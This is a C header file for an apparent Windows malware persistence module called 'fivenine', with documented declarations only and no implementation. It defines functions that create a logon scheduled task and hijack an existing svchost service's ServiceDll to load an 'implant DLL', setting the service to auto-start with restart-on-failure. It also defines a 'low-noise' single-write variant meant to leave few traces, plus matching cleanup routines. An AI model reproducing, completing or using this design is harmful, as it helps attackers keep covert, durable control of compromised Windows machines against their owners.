#ifndef FIVENINE_H
#define FIVENINE_H

#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>

/** Maximum sizes used by the module. */
enum { FIVENINE_NAME_MAX = 256, FIVENINE_DLL_PATH_MAX = 260 };

/** Minimal-persistence session state kept in memory. */
typedef struct fivenine_ctx_s {
    char service_name[FIVENINE_NAME_MAX];
    char original_dll[FIVENINE_DLL_PATH_MAX];
    uint32_t original_dll_type;
} fivenine_ctx_s;

/** Persistence module status codes. */
typedef enum fivenine_status_e {
    FIVENINE_OK = 0,
    FIVENINE_ERR_PARAM = -1,
    FIVENINE_ERR_NO_CANDIDAT = -2,
    FIVENINE_ERR_BACKUP = -3,
    FIVENINE_ERR_MODIFY = -4,
    FIVENINE_ERR_START = -5,
    FIVENINE_ERR_NO_STATE = -6,
    FIVENINE_ERR_IO = -7,
    FIVENINE_ERR_NOT_ADMIN = -100,
    FIVENINE_ERR_NO_SCM = -101
} fivenine_status_e;

/**
 * @brief Initialize a minimal-persistence context.
 *
 * @param[out] ctx Context to initialize (non-NULL).
 */
void fivenine_ctx_init(fivenine_ctx_s *ctx);

/**
 * @brief Check whether the process has elevated admin or SYSTEM rights.
 *
 * @return true if service modification is possible.
 */
bool fivenine_has_elevated_rights(void);

/**
 * @brief Create the logon scheduled task used for persistence.
 *
 * @return FIVENINE_OK on success.
 */
fivenine_status_e fivenine_install(void);

/**
 * @brief Remove the persistence scheduled task.
 *
 * @return FIVENINE_OK on success.
 */
fivenine_status_e fivenine_uninstall(void);

/**
 * @brief Check whether the scheduled task exists.
 *
 * @return true if the task is present.
 */
bool fivenine_is_installed(void);

/**
 * @brief Hijack the ServiceDll of an existing svchost service.
 *
 * The selected service is stopped, not disabled, outside the blocklist, and
 * already has a ServiceDll. The start type becomes AUTO_START and a
 * RESTART/5000 failure action is added. The original state is saved in the
 * registry for SVC_UNPERSIST.
 *
 * @param[in]  dll_path Implant DLL path.
 * @param[out] info_out Status message buffer (non-NULL).
 * @param[in]  info_len Buffer size.
 *
 * @return FIVENINE_OK or an error code.
 */
fivenine_status_e fivenine_svc_install(const char *dll_path, char *info_out, size_t info_len);

/**
 * @brief Restore the hijacked service and delete the backup.
 *
 * Configuration is restored before stopping the service so cleanup remains
 * reliable even when the agent runs inside that service.
 *
 * @param[out] info_out Status message buffer.
 * @param[in]  info_len Buffer size.
 *
 * @return FIVENINE_OK or an error code.
 */
fivenine_status_e fivenine_svc_uninstall(char *info_out, size_t info_len);

/**
 * @brief Low-noise variant: a single ServiceDll write.
 *
 * The service must already be AUTO_START and stopped. No registry backup, no
 * failure action, and no service start. The original value is kept in @p ctx
 * for SVC_UNPERSIST_MIN within the same session.
 *
 * @param[in,out] ctx      Session context (non-NULL).
 * @param[in]     dll_path Implant DLL path.
 * @param[out]    info_out Status message buffer.
 * @param[in]     info_len Buffer size.
 *
 * @return FIVENINE_OK or an error code.
 */
fivenine_status_e fivenine_min_svc_install(fivenine_ctx_s *ctx, const char *dll_path,
                                           char *info_out, size_t info_len);

/**
 * @brief Restore the original ServiceDll from the session context.
 *
 * The service is not stopped: the running instance keeps the DLL loaded until
 * it stops or the machine reboots, but the next start uses the original.
 *
 * @param[in,out] ctx      Session context.
 * @param[out]    info_out Status message buffer.
 * @param[in]     info_len Buffer size.
 *
 * @return FIVENINE_OK or an error code.
 */
fivenine_status_e fivenine_min_svc_uninstall(fivenine_ctx_s *ctx, char *info_out, size_t info_len);

#endif /* FIVENINE_H */
